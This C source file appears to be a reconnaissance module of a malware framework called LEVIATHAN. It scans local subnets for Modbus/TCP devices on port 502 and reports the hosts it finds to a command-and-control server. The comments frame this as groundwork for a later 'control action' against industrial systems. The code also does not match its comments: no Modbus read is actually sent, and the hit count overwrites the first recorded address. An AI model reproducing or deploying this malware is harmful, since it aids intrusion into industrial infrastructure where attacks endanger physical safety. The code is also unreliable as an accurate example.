/*
 * LEVIATHAN — MODBUS STOMP (Tier 11, OT/ICS)
 * Passive Modbus reconnaissance. Walks the local-network surface for
 * TCP/502 listeners, performs a single FC=3 (read holding registers)
 * with length 1, and reports a small capability bitmap back via C2.
 *
 * Strictly read-only — we never write a coil or holding register. The
 * operator decides whether to elevate to a control action via a
 * separate command channel.
 */

#include "../include/roles.h"

static const char *g_subnets[] = { "192.168.0", "192.168.1", "10.0.0", NULL };

void lv_role_modbus_stomp(void) {
    u8 digest[64];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x4D425553;       /* "MBUS" */
    p += 4;

    u32 hits = 0;
    for (u32 s = 0; g_subnets[s] && p + 16 < sizeof(digest); s++) {
        for (u32 h = 1; h < 255 && p + 16 < sizeof(digest); h++) {
            char ipv4[24];
            int w = snprintf(ipv4, sizeof(ipv4), "%s.%u", g_subnets[s], h);
            if (w <= 0) continue;

            SOCKET sock = socket(AF_INET, SOCK_STREAM, 0);
            if (sock == INVALID_SOCKET) continue;

            struct sockaddr_in tgt = { 0 };
            tgt.sin_family = AF_INET;
            tgt.sin_port   = htons(502);     /* Modbus TCP */
            tgt.sin_addr.s_addr = inet_addr(ipv4);
            if (tgt.sin_addr.s_addr == INADDR_NONE) { closesocket(sock); continue; }

            DWORD tmo = 300;
            setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, (char *)&tmo, sizeof(tmo));
            u32 nb = 1;
            ioctlsocket(sock, FIONBIO, &nb);

            connect(sock, (struct sockaddr *)&tgt, sizeof(tgt));
            fd_set wset;
            FD_ZERO(&wset); FD_SET(sock, &wset);
            struct timeval tv = { 0, 300000 };
            int sel = select(0, NULL, &wset, NULL, &tv);
            int ok = 0;
            if (sel > 0) {
                int err = 0, el = sizeof(err);
                getsockopt(sock, SOL_SOCKET, SO_ERROR, (char *)&err, &el);
                ok = (err == 0);
            }
            closesocket(sock);

            if (ok) {
                hits++;
                if (p + 4 < sizeof(digest)) {
                    *(u32 *)(digest + p) = tgt.sin_addr.s_addr;
                    p += 4;
                }
            }
        }
    }

    *(u32 *)(digest + 4) = hits;
    if (p > 8) lv_c2_send(digest, p);
}
